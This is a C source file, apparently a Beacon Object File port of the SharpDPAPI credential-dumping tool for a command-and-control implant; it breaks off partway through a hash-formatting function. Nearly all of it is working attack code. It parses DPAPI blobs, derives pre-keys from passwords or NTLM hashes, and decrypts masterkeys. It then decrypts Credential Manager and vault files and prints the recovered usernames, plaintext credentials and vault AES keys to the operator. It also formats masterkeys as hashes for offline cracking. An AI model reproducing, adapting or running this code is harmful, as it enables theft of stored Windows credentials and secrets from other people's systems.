/*
 * dpapi.c — Core DPAPI parsing and masterkey decryption
 * Ported from SharpDPAPI/lib/Dpapi.cs (2203 lines of C#)
 *
 * This is the largest and most critical shared module.
 * It handles:
 *   - DPAPI blob parsing and decryption
 *   - Masterkey file parsing and decryption
 *   - Credential file parsing
 *   - Vault policy/credential parsing
 *   - Certificate private key parsing
 *   - Masterkey cache management
 */
#include "dpapi_common.h"
#include "beacon.h"

/* ============================================================
 * Masterkey Cache Operations
 * ============================================================ */

void mk_cache_init(MASTERKEY_CACHE* cache) {
    cache->head = NULL;
    cache->count = 0;
}

void mk_cache_free(MASTERKEY_CACHE* cache) {
    MASTERKEY_CACHE_ENTRY* entry = cache->head;
    while (entry) {
        MASTERKEY_CACHE_ENTRY* next = entry->next;
        intFree(entry);
        entry = next;
    }
    cache->head = NULL;
    cache->count = 0;
}

BOOL mk_cache_add(MASTERKEY_CACHE* cache, const GUID* guid, const BYTE* sha1) {
    /* Check if already exists */
    if (mk_cache_lookup(cache, guid)) return TRUE;

    MASTERKEY_CACHE_ENTRY* entry = (MASTERKEY_CACHE_ENTRY*)intAlloc(sizeof(MASTERKEY_CACHE_ENTRY));
    if (!entry) return FALSE;

    memcpy(&entry->guid, guid, sizeof(GUID));
    memcpy(entry->sha1, sha1, 20);
    entry->next = cache->head;
    cache->head = entry;
    cache->count++;
    return TRUE;
}

BYTE* mk_cache_lookup(MASTERKEY_CACHE* cache, const GUID* guid) {
    MASTERKEY_CACHE_ENTRY* entry = cache->head;
    while (entry) {
        if (memcmp(&entry->guid, guid, sizeof(GUID)) == 0)
            return entry->sha1;
        entry = entry->next;
    }
    return NULL;
}

void mk_cache_print(MASTERKEY_CACHE* cache) {
    MASTERKEY_CACHE_ENTRY* entry = cache->head;
    BeaconPrintf(CALLBACK_OUTPUT, "\n[*] Masterkey Cache: %d entries\n", cache->count);
    while (entry) {
        char* guid_str = guid_to_string(&entry->guid);
        char* sha1_hex = bytes_to_hex(entry->sha1, 20);
        if (guid_str && sha1_hex) {
            BeaconPrintf(CALLBACK_OUTPUT, "    %s : %s\n", guid_str, sha1_hex);
        }
        if (guid_str) intFree(guid_str);
        if (sha1_hex) intFree(sha1_hex);
        entry = entry->next;
    }
}

/* ============================================================
 * DPAPI Blob Parsing
 * ============================================================ */

BOOL parse_dpapi_blob(const BYTE* raw, int raw_len, DPAPI_BLOB* blob) {
    if (!raw || raw_len < 44 || !blob) return FALSE;
    memset(blob, 0, sizeof(DPAPI_BLOB));

    int offset = 0;

    /* Version (4 bytes) */
    blob->version = *(DWORD*)(raw + offset);
    offset += 4;

    /* Credential provider GUID (16 bytes) */
    memcpy(&blob->provider, raw + offset, 16);
    offset += 16;

    /* Master key version (4 bytes) — skipped */
    offset += 4;

    /* Master key GUID (16 bytes) */
    memcpy(&blob->masterkey_guid, raw + offset, 16);
    offset += 16;

    /* Flags (4 bytes) */
    blob->flags = *(DWORD*)(raw + offset);
    offset += 4;

    /* Description length (4 bytes) + description */
    blob->description_len = *(DWORD*)(raw + offset);
    offset += 4;

    if (blob->description_len > 0) {
        if (offset + (int)blob->description_len > raw_len) return FALSE;
        blob->description = (wchar_t*)intAlloc(blob->description_len + 2);
        if (blob->description) {
            memcpy(blob->description, raw + offset, blob->description_len);
        }
        offset += blob->description_len;
    }

    /* Crypto algorithm (4 bytes) */
    if (offset + 4 > raw_len) return FALSE;
    blob->alg_crypt = *(DWORD*)(raw + offset);
    offset += 4;

    /* Crypto algorithm key length (4 bytes) */
    if (offset + 4 > raw_len) return FALSE;
    blob->alg_crypt_len = *(DWORD*)(raw + offset);
    offset += 4;

    /* Salt length (4 bytes) + salt */
    if (offset + 4 > raw_len) return FALSE;
    blob->salt_len = *(DWORD*)(raw + offset);
    offset += 4;

    if (blob->salt_len > 0) {
        if (offset + (int)blob->salt_len > raw_len) return FALSE;
        blob->salt = (BYTE*)intAlloc(blob->salt_len);
        if (blob->salt) memcpy(blob->salt, raw + offset, blob->salt_len);
        offset += blob->salt_len;
    }

    /* HMAC key length (4 bytes) + hmac key */
    if (offset + 4 > raw_len) return FALSE;
    blob->hmac_key_len = *(DWORD*)(raw + offset);
    offset += 4;

    if (blob->hmac_key_len > 0) {
        if (offset + (int)blob->hmac_key_len > raw_len) return FALSE;
        blob->hmac_key = (BYTE*)intAlloc(blob->hmac_key_len);
        if (blob->hmac_key) memcpy(blob->hmac_key, raw + offset, blob->hmac_key_len);
        offset += blob->hmac_key_len;
    }

    /* Hash algorithm (4 bytes) */
    if (offset + 4 > raw_len) return FALSE;
    blob->alg_hash = *(DWORD*)(raw + offset);
    offset += 4;

    /* Hash algorithm length (4 bytes) */
    if (offset + 4 > raw_len) return FALSE;
    blob->alg_hash_len = *(DWORD*)(raw + offset);
    offset += 4;

    /* HMAC length (4 bytes) + HMAC */
    if (offset + 4 > raw_len) return FALSE;
    blob->hmac_len = *(DWORD*)(raw + offset);
    offset += 4;

    if (blob->hmac_len > 0) {
        if (offset + (int)blob->hmac_len > raw_len) return FALSE;
        blob->hmac = (BYTE*)intAlloc(blob->hmac_len);
        if (blob->hmac) memcpy(blob->hmac, raw + offset, blob->hmac_len);
        offset += blob->hmac_len;
    }

    /* Encrypted data length (4 bytes) + data */
    if (offset + 4 > raw_len) return FALSE;
    blob->data_len = *(DWORD*)(raw + offset);
    offset += 4;

    if (blob->data_len > 0) {
        if (offset + (int)blob->data_len > raw_len) return FALSE;
        blob->data = (BYTE*)intAlloc(blob->data_len);
        if (blob->data) memcpy(blob->data, raw + offset, blob->data_len);
        offset += blob->data_len;
    }

    /* Signature length (4 bytes) + signature */
    if (offset + 4 <= raw_len) {
        blob->sign_len = *(DWORD*)(raw + offset);
        offset += 4;

        if (blob->sign_len > 0 && offset + (int)blob->sign_len <= raw_len) {
            blob->sign = (BYTE*)intAlloc(blob->sign_len);
            if (blob->sign) memcpy(blob->sign, raw + offset, blob->sign_len);
        }
    }

    return TRUE;
}

void free_dpapi_blob(DPAPI_BLOB* blob) {
    if (!blob) return;
    if (blob->description) intFree(blob->description);
    if (blob->salt) intFree(blob->salt);
    if (blob->hmac_key) intFree(blob->hmac_key);
    if (blob->hmac) intFree(blob->hmac);
    if (blob->data) intFree(blob->data);
    if (blob->sign) intFree(blob->sign);
    memset(blob, 0, sizeof(DPAPI_BLOB));
}

/* ---- Describe and optionally decrypt a DPAPI blob ---- */
BOOL describe_dpapi_blob(const BYTE* raw, int raw_len,
                         MASTERKEY_CACHE* cache,
                         BOOL unprotect,
                         char** output, int* out_len) {
    DPAPI_BLOB blob;
    if (!parse_dpapi_blob(raw, raw_len, &blob)) return FALSE;

    /* Display blob metadata */
    char* guid_str = guid_to_string(&blob.masterkey_guid);
    char* provider_str = guid_to_string(&blob.provider);

    BeaconPrintf(CALLBACK_OUTPUT, "    version        : %d\n", blob.version);
    if (provider_str) {
        BeaconPrintf(CALLBACK_OUTPUT, "    provider       : %s\n", provider_str);
        intFree(provider_str);
    }

    if (guid_str) {
        BeaconPrintf(CALLBACK_OUTPUT, "    masterkey GUID : %s\n", guid_str);
    }

    BeaconPrintf(CALLBACK_OUTPUT, "    flags          : 0x%08x\n", blob.flags);

    if (blob.description) {
        char* desc = wide_to_utf8(blob.description);
        if (desc) {
            BeaconPrintf(CALLBACK_OUTPUT, "    description    : %s\n", desc);
            intFree(desc);
        }
    }

    /* Identify algorithms */
    const char* alg_crypt_name = "Unknown";
    switch (blob.alg_crypt) {
        case CALG_3DES: alg_crypt_name = "3DES"; break;
        case CALG_AES_256: alg_crypt_name = "AES-256"; break;
        case CALG_AES_128: alg_crypt_name = "AES-128"; break;
        case CALG_AES_192: alg_crypt_name = "AES-192"; break;
    }

    const char* alg_hash_name = "Unknown";
    switch (blob.alg_hash) {
        case CALG_SHA1: alg_hash_name = "SHA1"; break;
        case CALG_SHA_256: alg_hash_name = "SHA256"; break;
        case CALG_SHA_512: alg_hash_name = "SHA512"; break;
        case CALG_HMAC: alg_hash_name = "HMAC"; break;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "    algCrypt       : %s (0x%x)\n", alg_crypt_name, blob.alg_crypt);
    BeaconPrintf(CALLBACK_OUTPUT, "    algHash        : %s (0x%x)\n", alg_hash_name, blob.alg_hash);

    if (blob.salt) {
        char* salt_hex = bytes_to_hex(blob.salt, blob.salt_len);
        if (salt_hex) {
            BeaconPrintf(CALLBACK_OUTPUT, "    salt           : %s\n", salt_hex);
            intFree(salt_hex);
        }
    }

    /* Attempt decryption if we have the masterkey */
    if (cache && guid_str) {
        BYTE* mk_sha1 = mk_cache_lookup(cache, &blob.masterkey_guid);

        if (mk_sha1) {
            BeaconPrintf(CALLBACK_OUTPUT, "    [*] Masterkey found in cache!\n");

            BYTE* decrypted = NULL;
            int dec_len = 0;

            if (!blob.data || blob.data_len == 0) {
                BeaconPrintf(CALLBACK_OUTPUT, "    [!] Blob has no encrypted data section\n");
            } else if (decrypt_blob(blob.data, blob.data_len,
                             mk_sha1, 20,
                             blob.alg_crypt, blob.alg_hash,
                             blob.salt, (int)blob.salt_len,
                             &decrypted, &dec_len)) {
                char* dec_hex = bytes_to_hex(decrypted, dec_len);
                if (dec_hex) {
                    BeaconPrintf(CALLBACK_OUTPUT, "    decrypted      : %s\n", dec_hex);
                    intFree(dec_hex);
                }

                if (output) {
                    /* Caller wants the decrypted bytes as output */
                    *output = (char*)decrypted;
                    if (out_len) *out_len = dec_len;
                    /* Note: caller must interpret as bytes, not string */
                } else {
                    intFree(decrypted);
                }
            } else {
                BeaconPrintf(CALLBACK_OUTPUT, "    [!] Decryption failed\n");
            }
        } else {
            BeaconPrintf(CALLBACK_OUTPUT, "    [!] Masterkey %s not found in cache\n",
                         guid_str);
        }
    }

    /* CryptUnprotectData path (for /unprotect flag) */
    if (unprotect) {
        DATA_BLOB dataIn, dataOut;
        dataIn.pbData = (BYTE*)raw;
        dataIn.cbData = raw_len;
        memset(&dataOut, 0, sizeof(dataOut));

#ifdef BOF
        if (CRYPT32$CryptUnprotectData(&dataIn, NULL, NULL, NULL, NULL, 0, &dataOut)) {
            char* dec_hex = bytes_to_hex(dataOut.pbData, dataOut.cbData);
            if (dec_hex) {
                BeaconPrintf(CALLBACK_OUTPUT, "    decrypted (unprotect) : %s\n", dec_hex);
                intFree(dec_hex);
            }
            KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, dataOut.pbData);
        }
#else
        if (CryptUnprotectData(&dataIn, NULL, NULL, NULL, NULL, 0, &dataOut)) {
            char* dec_hex = bytes_to_hex(dataOut.pbData, dataOut.cbData);
            if (dec_hex) {
                BeaconPrintf(CALLBACK_OUTPUT, "    decrypted (unprotect) : %s\n", dec_hex);
                intFree(dec_hex);
            }
            HeapFree(GetProcessHeap(), 0, dataOut.pbData);
        }
#endif
    }

    if (guid_str) intFree(guid_str);
    free_dpapi_blob(&blob);
    return TRUE;
}

/* ============================================================
 * Masterkey Decryption
 * ============================================================ */

/*
 * Decrypt a DPAPI masterkey blob using a pre-key.
 * Pre-key is derived from: password hash, NTLM hash, domain backup key, etc.
 *
 * Masterkey blob structure (fixed 16-byte salt, no saltLen field):
 * [0-3]   version
 * [4-19]  salt (16 bytes)
 * [20-23] rounds
 * [24-27] algHash
 * [28-31] algCrypt
 * [32+]   encrypted masterkey
 */
BOOL decrypt_masterkey(const BYTE* mk_bytes, int mk_len,
                       const BYTE* key, int key_len,
                       BYTE* out_sha1) {
    if (!mk_bytes || mk_len < 96 || !key || !out_sha1) return FALSE;

    const BYTE* salt = mk_bytes + 4;
    DWORD rounds = *(DWORD*)(mk_bytes + 20);
    DWORD alg_hash = *(DWORD*)(mk_bytes + 24);
    DWORD alg_crypt = *(DWORD*)(mk_bytes + 28);

    const BYTE* enc_data = mk_bytes + 32;
    int enc_len = mk_len - 32;
    if (enc_len <= 0) return FALSE;

    /* DerivePreKey: the PBKDF2 output holds the encryption key and IV directly */
    BYTE prekey[48];
    BYTE* decrypted = NULL;
    int dec_len = 0;
    int hash_len;

    if ((alg_hash == CALG_HMAC || alg_hash == CALG_SHA1) &&
        (alg_crypt == CALG_3DES || alg_crypt == CALG_3DES_112)) {
        /* PBKDF2-HMAC-SHA1, 32 bytes: key = [0..24], IV = [24..32] */
        hash_len = 20;
        if (!pbkdf2_hmac_sha1(key, key_len, salt, 16, rounds, prekey, 32))
            return FALSE;
        if (!triple_des_decrypt(prekey, 24, prekey + 24, 8,
                                enc_data, enc_len, &decrypted, &dec_len))
            return FALSE;
    } else if (alg_hash == CALG_SHA_512 && alg_crypt == CALG_AES_256) {
        /* PBKDF2-HMAC-SHA512, 48 bytes: key = [0..32], IV = [32..48] */
        hash_len = 64;
        if (!pbkdf2_hmac_sha512(key, key_len, salt, 16, rounds, prekey, 48))
            return FALSE;
        if (!aes_decrypt(prekey, 32, prekey + 32, 16,
                         enc_data, enc_len, &decrypted, &dec_len))
            return FALSE;
    } else {
        return FALSE;
    }

    /* Plaintext layout: [16 hmacSalt][hash_len HMAC]...[64-byte masterkey at end] */
    if (!decrypted || dec_len < 16 + hash_len + 64) {
        if (decrypted) intFree(decrypted);
        return FALSE;
    }
    const BYTE* master_key_full = decrypted + dec_len - 64;

    /* Integrity check (SharpDPAPI IsValidHMAC): round1 = HMAC(prekey, hmacSalt),
     * round2 = HMAC(round1, masterkey); must match plaintext[16..16+hash_len] */
    BYTE round1[64], round2[64];
    BOOL hmac_ok;
    if (hash_len == 64) {
        hmac_ok = hmac_sha512(key, key_len, decrypted, 16, round1) &&
                  hmac_sha512(round1, 64, master_key_full, 64, round2);
    } else {
        hmac_ok = hmac_sha1(key, key_len, decrypted, 16, round1) &&
                  hmac_sha1(round1, 20, master_key_full, 64, round2);
    }

    if (!hmac_ok || memcmp(decrypted + 16, round2, hash_len) != 0) {
        intFree(decrypted);
        return FALSE;
    }

    /* The masterkey SHA1 is the cache key for blob decryption */
    sha1_hash(master_key_full, 64, out_sha1);

    intFree(decrypted);
    return TRUE;
}

/* ---- SHA-based masterkey decryption (domain backup key path) ---- */
BOOL decrypt_masterkey_with_sha(const BYTE* mk_bytes, int mk_len,
                                const BYTE* sha_key, int key_len,
                                BYTE* out_sha1) {
    /* For domain backup key (PVK) decryption:
     * Use the SHA1 of the backup key as the pre-key */
    return decrypt_masterkey(mk_bytes, mk_len, sha_key, key_len, out_sha1);
}

/* ---- Derive pre-key from password ---- */
BOOL derive_pre_key(const char* password, const char* sid,
                    BOOL is_domain, int hash_type,
                    BYTE** out_key, int* key_len) {
    /*
     * User pre-key derivation:
     * 1. password -> NTLM hash (MD4 of UTF-16LE password)
     * 2. Or password -> SHA1 or SHA256 based on version
     * 3. Combine with SID
     */
    if (!password || !sid) return FALSE;

    /* Convert password to UTF-16LE */
    wchar_t* wpass = utf8_to_wide(password);
    if (!wpass) return FALSE;

    int wpass_len = wcslen(wpass) * sizeof(wchar_t);

    if (hash_type == 1) {
        /* SHA1 path */
        BYTE sha1[20];
        sha1_hash((BYTE*)wpass, wpass_len, sha1);

        wchar_t* wsid = utf8_to_wide(sid);
        if (!wsid) { intFree(wpass); return FALSE; }

        /* Pre-key is HMAC-SHA1(SHA1(password), SID-as-UTF16LE) */
        *out_key = (BYTE*)intAlloc(20);
        if (!*out_key) { intFree(wpass); intFree(wsid); return FALSE; }

        BOOL result = hmac_sha1(sha1, 20, (BYTE*)wsid,
                                wcslen(wsid) * sizeof(wchar_t), *out_key);
        *key_len = 20;

        intFree(wpass);
        intFree(wsid);
        return result;
    } else if (hash_type == 2) {
        /* NTLM path */
        BYTE ntlm[16];
        md4_hash((BYTE*)wpass, wpass_len, ntlm);

        /* The pre-key is HMAC-SHA1(NTLM, SID-as-UTF16LE) */
        wchar_t* wsid = utf8_to_wide(sid);
        if (!wsid) { intFree(wpass); return FALSE; }

        *out_key = (BYTE*)intAlloc(20);
        if (!*out_key) { intFree(wpass); intFree(wsid); return FALSE; }

        BOOL result = hmac_sha1(ntlm, 16, (BYTE*)wsid,
                                wcslen(wsid) * sizeof(wchar_t), *out_key);
        *key_len = 20;

        intFree(wpass);
        intFree(wsid);
        return result;
    }

    intFree(wpass);
    return FALSE;
}

/* ============================================================
 * Credential Parsing
 * ============================================================ */

BOOL describe_credential(const BYTE* data, int data_len,
                         MASTERKEY_CACHE* cache,
                         BOOL unprotect) {
    /*
     * Credential file structure:
     * [0-3]   version
     * [4-7]   size
     * [8-11]  unknown
     * [12+]   DPAPI blob
     */
    if (!data || data_len < 36) return FALSE;

    DWORD version = *(DWORD*)(data + 0);
    DWORD size = *(DWORD*)(data + 4);

    BeaconPrintf(CALLBACK_OUTPUT, "\n  Credential blob\n");
    BeaconPrintf(CALLBACK_OUTPUT, "    version  : %d\n", version);
    BeaconPrintf(CALLBACK_OUTPUT, "    size     : %d\n", size);

    /* The DPAPI blob starts at offset 12 */
    int blob_offset = 12;
    if (blob_offset >= data_len) return FALSE;

    char* dec = NULL;
    int dec_len = 0;
    BOOL result = describe_dpapi_blob(data + blob_offset, data_len - blob_offset,
                                      cache, unprotect, &dec, &dec_len);
    if (dec) {
        /* Decrypted content is a CRED_BLOB — parse and display it */
        parse_dec_cred_blob((const BYTE*)dec, dec_len);
        intFree(dec);
    }
    return result;
}

/* read_cred_string — read a DWORD-length-prefixed UTF-16 string from a blob
 * Args: data = blob, data_len = blob size, offset = in/out cursor,
 *       out = allocated UTF-8 string (caller frees, may be NULL on empty) */
static BOOL read_cred_string(const BYTE* data, int data_len, int* offset, char** out) {
    *out = NULL;
    if (*offset + 4 > data_len) return FALSE;
    DWORD len = *(DWORD*)(data + *offset);
    *offset += 4;
    if (len == 0) return TRUE;
    if (len > (DWORD)(data_len - *offset)) return FALSE;
    *out = wide_to_utf8_n((const wchar_t*)(data + *offset), (int)len / 2);
    *offset += len;
    return TRUE;
}

/* ---- Parse decrypted credential blob ---- */
BOOL parse_dec_cred_blob(const BYTE* data, int data_len) {
    /*
     * Decrypted credential blob layout (SharpDPAPI ParseDecCredBlob):
     * [0-3]   credFlags
     * [4-7]   credSize
     * [8-11]  unk0
     * [12-15] type
     * [16-19] flags
     * [20-27] lastWritten (FILETIME)
     * [28-31] unkFlagsOrSize
     * [32-35] persist
     * [36-39] attributeCount
     * [40-43] unk0
     * [44-47] unk1
     * [48+]   length-prefixed UTF-16: targetName, targetAlias, comment,
     *         unkData, userName, then credBlobLen + credential bytes
     */
    if (!data || data_len < 52) return FALSE;

    int offset = 0;
    offset += 4; /* credFlags */
    offset += 4; /* credSize */
    offset += 4; /* unk0 */
    offset += 4; /* type */
    offset += 4; /* flags */

    /* Sanity check (SharpDPAPI): a correct decryption yields a plausible
     * FILETIME — garbage here means the masterkey was wrong */
    LONGLONG last_written = *(LONGLONG*)(data + offset);
    offset += 8;
    if (last_written < 0x01C0000000000000LL || last_written > 0x01E0000000000000LL) {
        BeaconPrintf(CALLBACK_OUTPUT,
            "    [X] Decrypted data failed sanity check (incorrect masterkey)\n");
        return FALSE;
    }

    SYSTEMTIME st;
#ifdef BOF
    if (KERNEL32$FileTimeToSystemTime((const FILETIME*)&last_written, &st)) {
#else
    if (FileTimeToSystemTime((const FILETIME*)&last_written, &st)) {
#endif
        BeaconPrintf(CALLBACK_OUTPUT, "    LastWritten      : %04d-%02d-%02d %02d:%02d:%02d\n",
                     st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond);
    }

    offset += 4; /* unkFlagsOrSize */
    offset += 4; /* persist */
    offset += 4; /* attributeCount */
    offset += 4; /* unk0 */
    offset += 4; /* unk1 */

    char* target = NULL;
    if (!read_cred_string(data, data_len, &offset, &target)) return FALSE;
    if (target) {
        BeaconPrintf(CALLBACK_OUTPUT, "    TargetName       : %s\n", target);
        intFree(target);
    }

    char* alias = NULL;
    if (!read_cred_string(data, data_len, &offset, &alias)) return FALSE;
    if (alias) intFree(alias);

    char* comment = NULL;
    if (!read_cred_string(data, data_len, &offset, &comment)) return FALSE;
    if (comment) intFree(comment);

    char* unk_data = NULL;
    if (!read_cred_string(data, data_len, &offset, &unk_data)) return FALSE;
    if (unk_data) intFree(unk_data);

    char* username = NULL;
    if (!read_cred_string(data, data_len, &offset, &username)) return FALSE;
    if (username) {
        BeaconPrintf(CALLBACK_OUTPUT, "    UserName         : %s\n", username);
        intFree(username);
    }

    /* Credential blob (raw bytes, usually a UTF-16 password) */
    if (offset + 4 > data_len) return TRUE;
    DWORD cred_blob_size = *(DWORD*)(data + offset);
    offset += 4;
    if (cred_blob_size > (DWORD)(data_len - offset)) return TRUE;

    if (cred_blob_size > 0) {
        /* Credential bytes may be ASCII, UTF-16 or binary */
        BOOL ascii = TRUE;
        for (DWORD i = 0; i < cred_blob_size; i++) {
            BYTE c = data[offset + i];
            if (c < 0x20 || c > 0x7E) { ascii = FALSE; break; }
        }

        if (ascii) {
            char* pw = (char*)intAlloc(cred_blob_size + 1);
            if (pw) {
                memcpy(pw, data + offset, cred_blob_size);
                BeaconPrintf(CALLBACK_OUTPUT, "    Credential       : %s\n", pw);
                intFree(pw);
            }
        } else {
            char* pw = wide_to_utf8_n((const wchar_t*)(data + offset),
                                      (int)cred_blob_size / 2);
            if (pw && strlen(pw) > 0) {
                BeaconPrintf(CALLBACK_OUTPUT, "    Credential       : %s\n", pw);
                intFree(pw);
            } else {
                if (pw) intFree(pw);
                char* hex = bytes_to_hex(data + offset, cred_blob_size);
                if (hex) {
                    BeaconPrintf(CALLBACK_OUTPUT, "    Credential (hex) : %s\n", hex);
                    intFree(hex);
                }
            }
        }
    }

    return TRUE;
}

/* ============================================================
 * Vault Parsing
 * ============================================================ */

BOOL describe_vault_policy(const BYTE* data, int data_len,
                           MASTERKEY_CACHE* cache,
                           BYTE** aes128_key, BYTE** aes256_key,
                           char** output) {
    /*
     * Policy.vpol structure (SharpDPAPI DescribeVaultPolicy):
     * [0-3]    version
     * [4-19]   vault GUID
     * [20-23]  name length
     * [24+]    name (UTF-16)
     * [+12]    unk0/unk1/unk2
     * [+4]     keyLen (policy key struct size)
     * [+32]    unk0/unk1 GUIDs
     * [+4]     keyBlobLen
     * [+]      DPAPI blob (decrypts to both AES keys)
     */
    if (!data || data_len < 64) return FALSE;

    int offset = 0;
    DWORD version = *(DWORD*)(data + offset); offset += 4;

    GUID vpol_guid;
    memcpy(&vpol_guid, data + offset, 16); offset += 16;

    BeaconPrintf(CALLBACK_OUTPUT, "\n  Vault Policy\n");
    BeaconPrintf(CALLBACK_OUTPUT, "    version  : %d\n", version);

    char* guid_str = guid_to_string(&vpol_guid);
    if (guid_str) {
        BeaconPrintf(CALLBACK_OUTPUT, "    GUID     : %s\n", guid_str);
        intFree(guid_str);
    }

    /* Name */
    if (offset + 4 > data_len) return TRUE;
    DWORD name_len = *(DWORD*)(data + offset); offset += 4;
    if (name_len > (DWORD)(data_len - offset)) return TRUE;
    if (name_len > 0) {
        char* name = wide_to_utf8_n((const wchar_t*)(data + offset), (int)name_len / 2);
        if (name) {
            BeaconPrintf(CALLBACK_OUTPUT, "    name     : %s\n", name);
            intFree(name);
        }
        offset += name_len;
    }

    /* Skip unk0/unk1/unk2, keyLen, unk GUIDs — then keyBlobLen + blob */
    if (offset + 12 + 4 + 32 + 4 > data_len) return TRUE;
    offset += 12;
    offset += 4;
    offset += 32;

    DWORD blob_len = *(DWORD*)(data + offset); offset += 4;
    if (blob_len == 0 || blob_len > (DWORD)(data_len - offset)) return TRUE;

    char* dec = NULL;
    int dec_len = 0;
    describe_dpapi_blob(data + offset, blob_len, cache, FALSE, &dec, &dec_len);
    if (dec) {
        if (parse_dec_policy_blob((const BYTE*)dec, dec_len, aes128_key, aes256_key)) {
            char* k128 = bytes_to_hex(*aes128_key, 16);
            char* k256 = bytes_to_hex(*aes256_key, 32);
            if (k128) {
                BeaconPrintf(CALLBACK_OUTPUT, "    aes128 key : %s\n", k128);
                intFree(k128);
            }
            if (k256) {
                BeaconPrintf(CALLBACK_OUTPUT, "    aes256 key : %s\n", k256);
                intFree(k256);
            }
        }
        intFree(dec);
    }

    return TRUE;
}

BOOL describe_vault_cred(const BYTE* data, int data_len,
                         const BYTE* aes128_key, const BYTE* aes256_key,
                         char** output) {
    /*
     * Vault credential (.vcrd) structure (SharpDPAPI DescribeVaultCred):
     * [0-15]  schema GUID
     * [16-19] unk0
     * [20-27] lastWritten (FILETIME)
     * [28-35] unk1/unk2
     * [36-39] friendlyNameLen
     * [40+]   friendlyName (UTF-16), then attribute map:
     *         mapLen(4) + mapLen/12 entries of {id(4), offset(4), unk(4)}
     * Each attribute at its absolute offset: +16 cruft (+4 if id >= 100),
     * dataLen(4), IVPresent(1), then IVLen(4) + IV + AES-256-CBC data
     */
    if (!data || data_len < 44) return FALSE;

    BeaconPrintf(CALLBACK_OUTPUT, "\n  Vault Credential\n");

    int offset = 0;

    GUID schema;
    memcpy(&schema, data + offset, 16);
    offset += 16;

    char* schema_str = guid_to_string(&schema);
    if (schema_str) {
        BeaconPrintf(CALLBACK_OUTPUT, "    schema   : %s\n", schema_str);
        intFree(schema_str);
    }

    offset += 4; /* unk0 */

    LONGLONG last_written = *(LONGLONG*)(data + offset); offset += 8;
    SYSTEMTIME st;
#ifdef BOF
    if (KERNEL32$FileTimeToSystemTime((const FILETIME*)&last_written, &st)) {
#else
    if (FileTimeToSystemTime((const FILETIME*)&last_written, &st)) {
#endif
        BeaconPrintf(CALLBACK_OUTPUT, "    LastWritten : %04d-%02d-%02d %02d:%02d:%02d\n",
                     st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond);
    }

    offset += 8; /* unk1/unk2 */

    if (offset + 4 > data_len) return TRUE;
    DWORD name_len = *(DWORD*)(data + offset); offset += 4;
    if (name_len > (DWORD)(data_len - offset)) return TRUE;
    if (name_len > 0) {
        char* name = wide_to_utf8_n((const wchar_t*)(data + offset), (int)name_len / 2);
        if (name) {
            BeaconPrintf(CALLBACK_OUTPUT, "    FriendlyName : %s\n", name);
            intFree(name);
        }
        offset += name_len;
    }

    if (offset + 4 > data_len) return TRUE;
    DWORD map_len = *(DWORD*)(data + offset); offset += 4;
    if (map_len > (DWORD)(data_len - offset)) return TRUE;
    DWORD attr_count = map_len / 12;
    if (attr_count == 0 || attr_count > 32) return TRUE;

    if (!aes256_key) return TRUE; /* no vault keys — cannot decrypt attributes */

    for (DWORD i = 0; i < attr_count; i++) {
        if (offset + 12 > data_len) break;
        DWORD attr_id  = *(DWORD*)(data + offset);
        DWORD attr_off = *(DWORD*)(data + offset + 4);
        offset += 12;

        int aoff = (int)attr_off + 16;
        if (attr_id >= 100) aoff += 4; /* complex attribute extra DWORD */
        if (aoff < 0 || aoff + 5 > data_len) continue;

        DWORD alen = *(DWORD*)(data + aoff); aoff += 4;
        if (alen == 0 || alen > (DWORD)(data_len - aoff)) continue;

        BOOL iv_present = (data[aoff] != 0); aoff += 1;
        if (!iv_present) continue; /* non-IV attributes are not displayed by SharpDPAPI */

        if (aoff + 4 > data_len) continue;
        DWORD iv_len = *(DWORD*)(data + aoff); aoff += 4;
        if (iv_len != 16 || iv_len > (DWORD)(data_len - aoff)) continue;
        const BYTE* iv = data + aoff; aoff += iv_len;

        int dlen = (int)alen - 1 - 4 - (int)iv_len;
        if (dlen <= 0 || dlen > data_len - aoff) continue;

        BYTE* dec = NULL;
        int dec_len = 0;
        if (aes_decrypt(aes256_key, 32, iv, 16, data + aoff, dlen, &dec, &dec_len) && dec) {
            describe_vault_item(dec, dec_len, NULL);
            intFree(dec);
        }
    }

    return TRUE;
}

BOOL describe_vault_item(const BYTE* data, int data_len, char** output) {
    /* Decrypted vault item (KULL_M_CRED_VAULT_CLEAR):
     * version(4), count(4), unk(4), then count entries of {id(4), size(4), UTF-16 data} */
    if (!data || data_len < 12) return FALSE;

    int offset = 0;
    offset += 4; /* version */
    DWORD count = *(DWORD*)(data + offset); offset += 4;
    offset += 4; /* unk */
    if (count == 0 || count > 64) return FALSE;

    for (DWORD i = 0; i < count; i++) {
        if (offset + 8 > data_len) break;
        DWORD id   = *(DWORD*)(data + offset); offset += 4;
        DWORD size = *(DWORD*)(data + offset); offset += 4;
        if (size == 0 || size > (DWORD)(data_len - offset)) break;

        const char* label = "Property";
        if (id == 1)      label = "Resource";
        else if (id == 2) label = "Identity";
        else if (id == 3) label = "Authenticator";

        char* text = wide_to_utf8_n((const wchar_t*)(data + offset), (int)size / 2);
        if (text && strlen(text) > 0) {
            BeaconPrintf(CALLBACK_OUTPUT, "    %-13s : %s\n", label, text);
        }
        if (text) intFree(text);
        offset += size;
    }

    return TRUE;
}

/* ============================================================
 * Preferred Key (auto-discovery which masterkey is current)
 * ============================================================ */

GUID get_preferred_key(const BYTE* preferred_bytes, int pref_len) {
    GUID guid;
    memset(&guid, 0, sizeof(GUID));

    if (preferred_bytes && pref_len >= 16) {
        memcpy(&guid, preferred_bytes, 16);
    }
    return guid;
}

/* ============================================================
 * Hash Output (JTR / Hashcat formats)
 * ============================================================ */

char* format_hash(const BYTE* mk_bytes, int mk_len, const char* sid) {
    /*
     * Format: $DPAPImk$<version>*<user_sid>*<salt_hex>*<rounds>*<hash_alg>*<crypt_alg>*<encrypted_hex>
     */
    if (!mk_bytes || mk_len < 32 || !sid) return NULL;

    /* Fixed layout: version(4), salt(16), rounds(4), algHash(4), algCrypt(4), enc[] */
    DWORD version = *(DWORD*)(mk_bytes);
    const BYTE* salt = mk_bytes + 4;
    DWORD salt_len = 16;
    DWORD rounds = *(DWORD*)(mk_bytes + 20);
    DWORD alg_hash = *(DWORD*)(mk_bytes + 24);
    DWORD alg_crypt = *(DWORD*)(mk_bytes + 28);

    const BYTE* enc_data = mk_bytes + 32;
    int enc_len = mk_len - 32;
    if (enc_len <= 0) return NULL;

